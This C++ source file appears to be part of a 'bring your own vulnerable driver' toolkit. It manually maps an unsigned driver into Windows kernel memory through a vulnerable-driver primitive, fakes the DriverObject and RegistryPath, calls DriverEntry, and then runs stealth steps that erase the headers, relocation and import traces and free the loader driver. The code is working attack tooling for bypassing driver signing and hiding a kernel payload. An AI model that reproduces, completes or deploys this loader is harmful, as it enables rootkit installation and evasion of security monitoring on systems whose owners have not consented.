// pe_map.cpp — Manual PE mapper.
// Maps an unsigned driver image into kernel memory via IPrimitive.
//
// Flow:
//   1. Load PE from disk.
//   2. Allocate non-paged pool via alloc_kernel().
//   3. Apply base relocations in-process (against the alloc'd kbase).
//   4. Resolve imports via nt::enumerate_exports (kernel read).
//   5. Write headers + sections to kernel.
//   6. Call the entry point (DriverEntry) via execute_at() or a stub.
//      Entry is wrapped in SEH so a payload fault doesn't BSOD the VM.

#define NOMINMAX
#include "primitive.hpp"
#include "stealth.hpp"
#include <windows.h>
#include <winnt.h>
#include <psapi.h>
#include <vector>
#include <string>
#include <unordered_map>
#include <cstring>
#include <iostream>
#include <stdexcept>

#pragma comment(lib, "psapi.lib")

namespace byovd {

// Forward declarations from nt.cpp
namespace nt {
    uint64_t find_ntoskrnl_base(IPrimitive&);
    std::unordered_map<std::string,uint32_t> enumerate_exports(IPrimitive&, uint64_t);
}

// ----------------------------------------------------------------
// PeImage — minimal in-process PE loader (file → raw buffer).
// ----------------------------------------------------------------
struct PeImage {
    std::vector<uint8_t>  raw;
    IMAGE_NT_HEADERS64*   nt{};

    bool load(const std::wstring& path) {
        HANDLE h = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ,
                               nullptr, OPEN_EXISTING, 0, nullptr);
        if (h == INVALID_HANDLE_VALUE) return false;
        LARGE_INTEGER sz{};
        GetFileSizeEx(h, &sz);
        if (sz.QuadPart == 0 || sz.QuadPart > 32*1024*1024) { CloseHandle(h); return false; }
        raw.resize(static_cast<size_t>(sz.QuadPart));
        DWORD read{};
        ReadFile(h, raw.data(), static_cast<DWORD>(raw.size()), &read, nullptr);
        CloseHandle(h);
        if (read != raw.size()) return false;

        auto* dos = reinterpret_cast<IMAGE_DOS_HEADER*>(raw.data());
        if (dos->e_magic != IMAGE_DOS_SIGNATURE) return false;
        nt = reinterpret_cast<IMAGE_NT_HEADERS64*>(raw.data() + dos->e_lfanew);
        return nt->Signature == IMAGE_NT_SIGNATURE &&
               nt->FileHeader.Machine == IMAGE_FILE_MACHINE_AMD64;
    }

    uint64_t preferred_base() const { return nt->OptionalHeader.ImageBase; }
    uint32_t image_size()     const { return nt->OptionalHeader.SizeOfImage; }
    uint32_t headers_size()   const { return nt->OptionalHeader.SizeOfHeaders; }
    uint32_t ep_rva()         const { return nt->OptionalHeader.AddressOfEntryPoint; }

    // Convert a RVA to a file offset by walking section headers.
    // Returns UINT32_MAX if the RVA does not fall within any section.
    uint32_t rva_to_raw(uint32_t rva) const {
        // Header data (before any section) maps 1:1
        if (rva < nt->OptionalHeader.SizeOfHeaders) return rva;
        auto* sec = IMAGE_FIRST_SECTION(nt);
        for (int i = 0; i < nt->FileHeader.NumberOfSections; ++i, ++sec) {
            uint32_t vend = sec->VirtualAddress + std::max(sec->Misc.VirtualSize, sec->SizeOfRawData);
            if (rva >= sec->VirtualAddress && rva < vend) {
                return sec->PointerToRawData + (rva - sec->VirtualAddress);
            }
        }
        return UINT32_MAX;
    }
};

// ----------------------------------------------------------------
// Step 1 — Base relocations (applied to in-process copy of raw data
// so that the bytes written to the kernel are already rebased).
// ----------------------------------------------------------------
static void apply_relocs(PeImage& pe, uint64_t new_base) {
    int64_t delta = static_cast<int64_t>(new_base)
                  - static_cast<int64_t>(pe.preferred_base());
    if (!delta) return;

    auto& dir = pe.nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
    if (!dir.VirtualAddress || !dir.Size) return;

    // Convert relocation directory RVA to raw file offset
    uint32_t reloc_raw = pe.rva_to_raw(dir.VirtualAddress);
    if (reloc_raw == UINT32_MAX || reloc_raw + dir.Size > pe.raw.size()) {
        std::cerr << "[pe_map] reloc directory out of range\n";
        return;
    }

    auto* block = reinterpret_cast<IMAGE_BASE_RELOCATION*>(pe.raw.data() + reloc_raw);
    uint32_t left = dir.Size;

    while (left >= sizeof(IMAGE_BASE_RELOCATION) && block->SizeOfBlock >= sizeof(IMAGE_BASE_RELOCATION)) {
        uint32_t nentries = (block->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / 2;
        auto* entries = reinterpret_cast<uint16_t*>(block + 1);
        for (uint32_t i = 0; i < nentries; ++i) {
            if ((entries[i] >> 12) != IMAGE_REL_BASED_DIR64) continue;
            uint32_t target_rva = block->VirtualAddress + (entries[i] & 0x0FFF);
            uint32_t target_raw = pe.rva_to_raw(target_rva);
            if (target_raw == UINT32_MAX || target_raw + 8 > pe.raw.size()) continue;
            auto* ptr = reinterpret_cast<uint64_t*>(pe.raw.data() + target_raw);
            *ptr += static_cast<uint64_t>(delta);
        }
        if (left < block->SizeOfBlock) break;
        left -= block->SizeOfBlock;
        block = reinterpret_cast<IMAGE_BASE_RELOCATION*>(
            reinterpret_cast<uint8_t*>(block) + block->SizeOfBlock);
    }
}

// ----------------------------------------------------------------
// Step 2 — Import resolution against ntoskrnl.
// Walks IAT and patches each thunk with the resolved kernel VA.
// ----------------------------------------------------------------
static bool resolve_imports(PeImage& pe, uint64_t kbase_image,
                             IPrimitive& prim) {
    auto& idir = pe.nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
    if (!idir.VirtualAddress) return true; // no imports

    uint64_t ntbase = nt::find_ntoskrnl_base(prim);
    if (!ntbase) {
        std::cerr << "[pe_map] Cannot find ntoskrnl base\n";
        return false;
    }
    auto exports = nt::enumerate_exports(prim, ntbase);

    uint32_t desc_raw = pe.rva_to_raw(idir.VirtualAddress);
    if (desc_raw == UINT32_MAX) {
        std::cerr << "[pe_map] Import directory RVA unmappable\n";
        return false;
    }
    auto* desc = reinterpret_cast<IMAGE_IMPORT_DESCRIPTOR*>(pe.raw.data() + desc_raw);

    for (; desc->Name; ++desc) {
        // We only handle ntoskrnl / hal imports here.
        uint32_t orig_raw = desc->OriginalFirstThunk
                            ? pe.rva_to_raw(desc->OriginalFirstThunk)
                            : UINT32_MAX;
        uint32_t thunk_raw = pe.rva_to_raw(desc->FirstThunk);
        if (thunk_raw == UINT32_MAX) continue;

        // Fall back to FirstThunk (ILT) when OriginalFirstThunk is 0
        if (orig_raw == UINT32_MAX) orig_raw = thunk_raw;

        auto* orig  = reinterpret_cast<IMAGE_THUNK_DATA64*>(pe.raw.data() + orig_raw);
        auto* thunk = reinterpret_cast<IMAGE_THUNK_DATA64*>(pe.raw.data() + thunk_raw);

        for (; orig->u1.AddressOfData; ++orig, ++thunk) {
            if (orig->u1.Ordinal & IMAGE_ORDINAL_FLAG64) {
                // Ordinal import — log but skip (HAL ordinals are rare in target drivers)
                std::cerr << "[pe_map] Ordinal import skipped: " << (orig->u1.Ordinal & 0xFFFF) << "\n";
                continue;
            }
            uint32_t ibn_raw = pe.rva_to_raw(static_cast<uint32_t>(orig->u1.AddressOfData));
            if (ibn_raw == UINT32_MAX) continue;
            auto* ibn = reinterpret_cast<IMAGE_IMPORT_BY_NAME*>(pe.raw.data() + ibn_raw);
            const std::string sym(reinterpret_cast<char*>(ibn->Name));
            auto it = exports.find(sym);
            if (it == exports.end()) {
                std::cerr << "[pe_map] Unresolved import: " << sym << "\n";
                return false;
            }
            thunk->u1.Function = ntbase + it->second;
        }
    }
    return true;
}

// ----------------------------------------------------------------
// Step 3 — Security cookie init (write __security_cookie to image).
// ----------------------------------------------------------------
static void init_security_cookie(PeImage& pe, uint64_t kbase_image) {
    auto& lc = pe.nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_LOAD_CONFIG];
    if (!lc.VirtualAddress || lc.Size < 96) return; // need at least up to SecurityCookie (offset 88+8=96)

    uint32_t lc_raw = pe.rva_to_raw(lc.VirtualAddress);
    if (lc_raw == UINT32_MAX || lc_raw + 96 > pe.raw.size()) return;

    // SecurityCookie is at offset 88 (0x58) in IMAGE_LOAD_CONFIG_DIRECTORY64
    uint64_t cookie_va{};
    std::memcpy(&cookie_va, pe.raw.data() + lc_raw + 88, 8);
    if (!cookie_va) return;

    uint32_t cookie_rva = static_cast<uint32_t>(cookie_va - pe.preferred_base());
    uint32_t cookie_raw = pe.rva_to_raw(cookie_rva);
    if (cookie_raw == UINT32_MAX || cookie_raw + 8 > pe.raw.size()) return;

    uint64_t cookie = 0x2B992DDFA23249D6ULL ^ GetTickCount64();
    std::memcpy(pe.raw.data() + cookie_raw, &cookie, 8);
}

// ----------------------------------------------------------------
// Public API
// ----------------------------------------------------------------
struct MapResult {
    uint64_t    kernel_base{};
    uint64_t    entry_point{};
    // Ranges for CLEANUP stealth measure
    uint64_t    reloc_kva{};
    uint32_t    reloc_size{};
    uint64_t    iat_kva{};
    uint32_t    iat_size{};
    uint32_t    headers_size{};
    bool        ok{ false };
    std::string error;
};

MapResult map_driver(IPrimitive& prim, const std::wstring& payload_path,
                     const StealthConfig& cfg = {}) {
    MapResult res{};

    PeImage pe;
    if (!pe.load(payload_path)) {
        res.error = "Failed to load PE";
        return res;
    }

    // Track reloc + IAT section ranges for CLEANUP
    if (cfg.is_set(StealthFlags::CLEANUP)) {
        auto* sec = IMAGE_FIRST_SECTION(pe.nt);
        for (int i = 0; i < pe.nt->FileHeader.NumberOfSections; ++i, ++sec) {
            const char* name = reinterpret_cast<const char*>(sec->Name);
            if (std::strncmp(name, ".reloc", 6) == 0) {
                res.reloc_kva  = sec->VirtualAddress; // will add kbase later
                res.reloc_size = sec->Misc.VirtualSize ? sec->Misc.VirtualSize : sec->SizeOfRawData;
            }
            if (std::strncmp(name, ".idata", 6) == 0) {
                res.iat_kva   = sec->VirtualAddress;
                res.iat_size  = sec->Misc.VirtualSize ? sec->Misc.VirtualSize : sec->SizeOfRawData;
            }
        }
    }
    res.headers_size = pe.headers_size();

    // Allocate kernel pool — use stealth tag if TAG is set
    uint64_t kbase = prim.alloc_kernel(pe.image_size(), cfg.alloc_tag());
    if (!kbase) { res.error = "alloc_kernel failed: " + prim.last_error(); return res; }

    // Convert section-relative VAs to absolute kernel VAs
    if (res.reloc_kva) res.reloc_kva += kbase;
    if (res.iat_kva)   res.iat_kva   += kbase;

    // Rebase, resolve imports, init cookie — all in the in-process buffer
    apply_relocs(pe, kbase);
    if (!resolve_imports(pe, kbase, prim)) {
        res.error = "Import resolution failed";
        prim.free_kernel(kbase);
        return res;
    }
    init_security_cookie(pe, kbase);

    // Write headers
    if (!prim.write_kernel(kbase, pe.raw.data(), pe.headers_size())) {
        res.error = "write headers: " + prim.last_error();
        prim.free_kernel(kbase);
        return res;
    }

    // Write sections
    auto* sec = IMAGE_FIRST_SECTION(pe.nt);
    for (int i = 0; i < pe.nt->FileHeader.NumberOfSections; ++i, ++sec) {
        if (!sec->SizeOfRawData) continue;
        uint64_t dst  = kbase + sec->VirtualAddress;
        uint8_t* src  = pe.raw.data() + sec->PointerToRawData;
        uint32_t size = sec->SizeOfRawData;
        if (sec->PointerToRawData + size > pe.raw.size()) {
            res.error = "section out of bounds";
            prim.free_kernel(kbase);
            return res;
        }
        if (!prim.write_kernel(dst, src, size)) {
            res.error = std::string("write section '")
                      + reinterpret_cast<char*>(sec->Name) + "': "
                      + prim.last_error();
            prim.free_kernel(kbase);
            return res;
        }
    }

    res.kernel_base = kbase;
    res.entry_point = kbase + pe.ep_rva();
    res.ok = true;
    std::cout << "[pe_map] Mapped at 0x" << std::hex << kbase
              << "  EP=0x" << res.entry_point << std::dec << "\n";
    return res;
}

// ----------------------------------------------------------------
// invoke_entry_with_stealth — call DriverEntry then run post-entry
// stealth measures in the prescribed order.
//
// Pre-entry stealth (TAG, REGPATH, DRIVEROBJ) must be set up before
// calling map_driver(); this function handles post-entry cleanup.
//
//   res      — from map_driver() (must be ok==true)
//   prim     — same primitive used for map_driver()
//   svc_name — primitive driver service name, for FREE measure
//   cfg      — same StealthConfig used for map_driver()
//
// Returns false if the entry call itself fails.
// ----------------------------------------------------------------
bool invoke_entry_with_stealth(IPrimitive& prim,
                               const MapResult& res,
                               const wchar_t* svc_name,
                               const StealthConfig& cfg) {
    if (!res.ok) return false;

    // Build fake DriverObject if requested
    uint64_t fake_driverobj = 0;
    if (cfg.is_set(StealthFlags::DRIVEROBJ))
        fake_driverobj = stealth_alloc_driver_object(prim, cfg);

    // Build fake RegistryPath if requested
    std::wstring rp_str = stealth_make_regpath(cfg);
    uint64_t fake_regpath_kva = 0;
    if (!rp_str.empty()) {
        // Allocate a UNICODE_STRING + data in kernel:
        // struct { USHORT Length; USHORT MaxLength; ULONG pad; ULONGLONG Buffer; } hdr (16 bytes)
        // followed by wchar_t[] data
        size_t rp_bytes = rp_str.size() * sizeof(wchar_t);
        size_t rp_alloc = 16 + rp_bytes;
        fake_regpath_kva = prim.alloc_kernel(rp_alloc, cfg.alloc_tag());
        if (fake_regpath_kva) {
            std::vector<uint8_t> buf(rp_alloc, 0);
            uint16_t len = static_cast<uint16_t>(rp_bytes);
            uint64_t buf_kva = fake_regpath_kva + 16;
            *reinterpret_cast<uint16_t*>(buf.data() + 0) = len;
            *reinterpret_cast<uint16_t*>(buf.data() + 2) = len + 2;
            *reinterpret_cast<uint64_t*>(buf.data() + 8) = buf_kva;
            std::memcpy(buf.data() + 16, rp_str.data(), rp_bytes);
            prim.write_kernel(fake_regpath_kva, buf.data(), rp_alloc);
        }
    }

    // Call DriverEntry(DriverObject, RegistryPath) via primitive execute_at
    bool entry_ok = prim.execute_at(res.entry_point,
                                    fake_driverobj,
                                    fake_regpath_kva ? fake_regpath_kva : 0);

    // Post-entry stealth — CLEANUP first, then HEADERS, then FREE
    stealth_post_entry(prim,
                       res.kernel_base,
                       res.headers_size,
                       res.reloc_kva, res.reloc_size,
                       res.iat_kva,   res.iat_size,
                       svc_name,
                       cfg);

    // Free temporary kernel allocations
    if (fake_driverobj)    prim.free_kernel(fake_driverobj,    cfg.alloc_tag());
    if (fake_regpath_kva)  prim.free_kernel(fake_regpath_kva,  cfg.alloc_tag());

    return entry_ok;
}

} // namespace byovd